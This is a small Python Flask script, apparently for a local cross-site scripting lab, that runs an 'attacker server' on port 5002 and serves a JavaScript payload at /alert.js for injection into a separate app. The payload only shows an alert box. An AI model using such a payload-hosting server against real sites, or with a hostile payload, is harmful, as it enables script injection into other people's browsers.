# alert_server.py
from flask import Flask, Response

# Create a completely separate Flask app for the attacker server
app = Flask(__name__)

# The simple JavaScript payload you want to serve
# You can customize the alert message if you like
ALERT_JAVASCRIPT = "alert('XSS from local alert_server!');"

# Define a route that will serve the JavaScript payload
@app.route('/alert.js', methods=['GET'])
def serve_alert_payload():
    """
    This function runs when the browser requests /alert.js.
    It sends back the ALERT_JAVASCRIPT content with the correct
    MIME type so the browser executes it as JavaScript.
    """
    print(f"[*] Attacker Server: Received request for /alert.js")
    # Create a Response object containing the JS payload
    # Set the mimetype to 'application/javascript'
    response = Response(ALERT_JAVASCRIPT, mimetype='application/javascript')
    print(f"[*] Attacker Server: Sending payload: {ALERT_JAVASCRIPT}")
    return response

# Optional: A root route just to check if the server is running
@app.route('/')
def index():
    return "Local Alert Server is running. Access /alert.js to get the payload."

if __name__ == '__main__':
    # --- IMPORTANT: Use a DIFFERENT port ---
    # If your main app (app.py) runs on 5001, use 5002 or another free port.
    attacker_port = 5002
    print(f"[*] Starting Local Attacker Server on http://localhost:{attacker_port}")
    # Run on 0.0.0.0 to be easily accessible from your main app
    app.run(host='0.0.0.0', port=attacker_port, debug=False) # debug=False is fine here